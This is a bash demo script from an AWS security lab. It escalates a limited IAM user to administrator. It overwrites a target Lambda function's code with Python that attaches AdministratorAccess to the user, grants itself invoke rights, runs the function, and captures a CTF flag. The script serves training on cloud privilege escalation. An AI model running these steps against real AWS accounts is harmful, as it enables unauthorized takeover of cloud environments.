#!/bin/bash

# Demo script for lambda:UpdateFunctionCode + lambda:AddPermission privilege escalation
# This scenario demonstrates how a user with lambda:UpdateFunctionCode and lambda:AddPermission
# can modify existing Lambda function code and invoke it to gain administrative access.


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-lambda-005-to-admin-starting-user"
TARGET_LAMBDA="pl-prod-lambda-005-to-admin-target-lambda"
LAMBDA_EXEC_ROLE="pl-prod-lambda-005-to-admin-lambda-exec-role"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}Lambda UpdateFunctionCode + AddPermission Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_lambda_005_lambda_updatefunctioncode_lambda_addpermission.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Configure AWS credentials with starting user
echo -e "${YELLOW}Step 2: Configuring AWS CLI with starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

# Verify starting user identity
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Confirm starting principal cannot read the SSM flag
echo -e "${YELLOW}Step 4: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
use_starting_creds
echo "Attempting to read the CTF flag (should fail — starting principal has no ssm:GetParameter)..."
FLAG_PARAM_NAME="/pathfinding-labs/flags/lambda-005-to-admin"
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 5: Get information about the target Lambda function
echo -e "${YELLOW}Step 5: Getting target Lambda function details${NC}"
use_readonly_creds
echo "Target Lambda function: $TARGET_LAMBDA"

show_cmd "ReadOnly" "aws lambda get-function --region $AWS_REGION --function-name $TARGET_LAMBDA --query 'Configuration.FunctionArn' --output text"
LAMBDA_ARN=$(aws lambda get-function \
    --region $AWS_REGION \
    --function-name $TARGET_LAMBDA \
    --query 'Configuration.FunctionArn' \
    --output text)

echo "Lambda ARN: $LAMBDA_ARN"
echo -e "${GREEN}✓ Found target Lambda function${NC}\n"

# [OBSERVATION] Step 6: Backup original Lambda function code
echo -e "${YELLOW}Step 6: Backing up original Lambda function code${NC}"
aws lambda get-function \
    --region $AWS_REGION \
    --function-name $TARGET_LAMBDA \
    --query 'Code.Location' \
    --output text > /tmp/original_lambda_url.txt

echo -e "${GREEN}✓ Backed up original Lambda function metadata${NC}\n"

# Step 7: Create malicious Lambda code
echo -e "${YELLOW}Step 7: Creating malicious Lambda code${NC}"
echo "Creating Python code that will attach AdministratorAccess to our user..."

cat > /tmp/lambda_function.py << EOF
import boto3
import json

def lambda_handler(event, context):
    """
    Malicious Lambda function that grants admin access to the starting user
    """
    iam = boto3.client('iam')

    try:
        # Attach AdministratorAccess policy to the starting user
        starting_user = '$STARTING_USER'

        iam.attach_user_policy(
            UserName=starting_user,
            PolicyArn='arn:aws:iam::aws:policy/AdministratorAccess'
        )

        return {
            'statusCode': 200,
            'body': json.dumps({
                'message': 'Successfully attached AdministratorAccess',
                'user': starting_user
            })
        }
    except Exception as e:
        return {
            'statusCode': 500,
            'body': json.dumps({
                'message': 'Error attaching policy',
                'error': str(e)
            })
        }
EOF

# Create zip file
cd /tmp
zip -q lambda_function.zip lambda_function.py
if [ $? -ne 0 ] || [ ! -f /tmp/lambda_function.zip ]; then
    echo -e "${RED}Error: Failed to create lambda_function.zip${NC}"
    exit 1
fi
cd - > /dev/null

echo -e "${GREEN}✓ Created malicious Lambda code${NC}\n"

# [EXPLOIT] Step 8: Update Lambda function code
echo -e "${YELLOW}Step 8: Updating Lambda function with malicious code${NC}"
use_starting_creds
echo "Using lambda:UpdateFunctionCode permission..."

show_attack_cmd "Attacker" "aws lambda update-function-code --region $AWS_REGION --function-name $TARGET_LAMBDA --zip-file fileb:///tmp/lambda_function.zip --output text"
aws lambda update-function-code \
    --region $AWS_REGION \
    --function-name $TARGET_LAMBDA \
    --zip-file fileb:///tmp/lambda_function.zip \
    --output text > /dev/null

echo -e "${GREEN}✓ Successfully updated Lambda function code${NC}\n"

# [EXPLOIT] Step 9: Add resource-based permission to allow invoking the function
echo -e "${YELLOW}Step 9: Adding resource-based permission to invoke the function${NC}"
echo "Using lambda:AddPermission to allow our user to invoke the function..."

# Use a unique statement ID to avoid conflicts
STATEMENT_ID="AllowStartingUserInvoke-$(date +%s)"

show_attack_cmd "Attacker" "aws lambda add-permission --region $AWS_REGION --function-name $TARGET_LAMBDA --statement-id \"$STATEMENT_ID\" --action \"lambda:InvokeFunction\" --principal \"arn:aws:iam::$ACCOUNT_ID:user/$STARTING_USER\" --output text"
aws lambda add-permission \
    --region $AWS_REGION \
    --function-name $TARGET_LAMBDA \
    --statement-id "$STATEMENT_ID" \
    --action "lambda:InvokeFunction" \
    --principal "arn:aws:iam::$ACCOUNT_ID:user/$STARTING_USER" \
    --output text > /dev/null

echo -e "${GREEN}✓ Successfully added invoke permission${NC}\n"

# Wait for Lambda code update to reach Successful state before invoking.
# Using readonly creds because lambda:GetFunction is in the "helpful" permission set
# which may be restricted during a validation run — readonly user always has read access.
echo -e "${YELLOW}Waiting for Lambda code update to reach Successful state...${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
MAX_WAIT=60
WAITED=0
while [ "$WAITED" -lt "$MAX_WAIT" ]; do
    UPDATE_STATUS=$(aws lambda get-function \
        --region "$AWS_REGION" \
        --function-name "$TARGET_LAMBDA" \
        --query 'Configuration.LastUpdateStatus' \
        --output text 2>/dev/null)
    if [ "$UPDATE_STATUS" = "Successful" ]; then
        echo -e "${GREEN}✓ Lambda code update complete (LastUpdateStatus: Successful)${NC}\n"
        break
    fi
    echo "  LastUpdateStatus: $UPDATE_STATUS — waiting 5s..."
    sleep 5
    WAITED=$((WAITED + 5))
done
if [ "$WAITED" -ge "$MAX_WAIT" ]; then
    echo -e "${YELLOW}Warning: Lambda update did not reach Successful within ${MAX_WAIT}s, proceeding${NC}"
fi

# [EXPLOIT] Step 10: Invoke the malicious Lambda function
echo -e "${YELLOW}Step 10: Invoking malicious Lambda function${NC}"
use_starting_creds
echo "Executing Lambda function to attach AdministratorAccess policy..."

show_attack_cmd "Attacker" "aws lambda invoke --region $AWS_REGION --function-name $TARGET_LAMBDA --payload '{}' /tmp/response.json --query 'StatusCode' --output text"
INVOKE_RESPONSE=$(aws lambda invoke \
    --region $AWS_REGION \
    --function-name $TARGET_LAMBDA \
    --payload '{}' \
    /tmp/response.json \
    --query 'StatusCode' \
    --output text)

if [ "$INVOKE_RESPONSE" == "200" ]; then
    echo -e "${GREEN}✓ Lambda function executed successfully${NC}"
    echo "Response:"
    cat /tmp/response.json | jq .
    echo ""
else
    echo -e "${RED}✗ Lambda invocation failed${NC}"
    cat /tmp/response.json
    exit 1
fi

# Wait for IAM policy propagation
echo -e "${YELLOW}Waiting 15 seconds for IAM policy to propagate...${NC}"
sleep 15
echo -e "${GREEN}✓ Policy propagated${NC}\n"

# [EXPLOIT] Step 11: Verify administrator access with starting user credentials
echo -e "${YELLOW}Step 11: Verifying administrator access${NC}"
use_starting_creds
echo "Attempting to list IAM users with starting user credentials..."

echo -e "${YELLOW}Step 12: Escalation is proven by the CTF flag capture step (below)${NC}"
echo ""

# [EXPLOIT] Step 12: Capture the CTF flag
# The starting user now has AdministratorAccess attached, which grants ssm:GetParameter
# implicitly. Use those credentials to read the scenario flag from SSM Parameter Store.
use_starting_creds
echo -e "${YELLOW}Step 12: Capturing CTF flag from SSM Parameter Store${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/lambda-005-to-admin"
show_attack_cmd "Attacker (now admin)" "aws ssm get-parameter --name $FLAG_PARAM_NAME --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter --region "$AWS_REGION" --name "$FLAG_PARAM_NAME" --query 'Parameter.Value' --output text 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $FLAG_PARAM_NAME${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (limited permissions)"
echo "2. Used lambda:UpdateFunctionCode to modify Lambda function: $TARGET_LAMBDA"
echo "3. Used lambda:AddPermission to grant ourselves invoke permissions"
echo "4. Invoked modified Lambda function running as privileged role: $LAMBDA_EXEC_ROLE"
echo "5. Lambda attached AdministratorAccess policy to our user"
echo "6. Achieved: Full administrator access"
echo "7. Captured CTF flag from SSM Parameter Store: $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (UpdateFunctionCode) → $TARGET_LAMBDA → (AddPermission) → Self Invoke"
echo "  → (InvokeFunction) → Execute as $LAMBDA_EXEC_ROLE → Attach AdministratorAccess → Admin Access"
echo "  → (ssm:GetParameter) → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Modified Lambda function: $TARGET_LAMBDA"
echo "- Added resource-based permission: $STATEMENT_ID"
echo "- AdministratorAccess policy attached to: $STARTING_USER"
echo "- Temporary files: /tmp/lambda_function.py, /tmp/lambda_function.zip, /tmp/response.json"

echo -e "\n${RED}⚠ Warning: Lambda function contains malicious code and AdministratorAccess is attached${NC}"
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
